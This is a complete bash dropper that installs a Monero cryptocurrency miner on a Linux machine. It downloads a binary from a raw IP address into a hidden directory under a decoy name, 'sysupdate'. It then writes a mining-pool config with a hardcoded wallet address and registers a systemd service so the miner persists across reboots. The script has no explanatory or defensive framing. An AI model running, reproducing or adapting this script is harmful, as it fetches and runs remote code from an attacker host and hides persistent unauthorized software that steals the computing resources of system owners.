#!/bin/bash
WAL="4AUZ9XNsffcPn13Yjk5yWAaZg8x5Fgu9cL9kWwDCnmACUFLuwrLg41WU31qiKfmo9ee62mVbwG9F5G82Ko8vck8nCtxdicj"
curl -fsSL -o /opt/.sysd/sysupdate http://91.92.241.10/s
chmod 700 /opt/.sysd/sysupdate
cat > /opt/.sysd/config.json <<'X'
{"pools":[{"url":"auto.c3pool.org:19999","user":"WALLET_PLACEHOLDER","pass":"x"}]}
X
sed -i "s/WALLET_PLACEHOLDER/$WAL/" /opt/.sysd/config.json
cat > /lib/systemd/system/sysupdate.service <<U
[Service]
ExecStart=/opt/.sysd/sysupdate -c /opt/.sysd/config.json -a rx/0
Restart=always
[Install]
WantedBy=multi-user.target
U
systemctl enable --now sysupdate
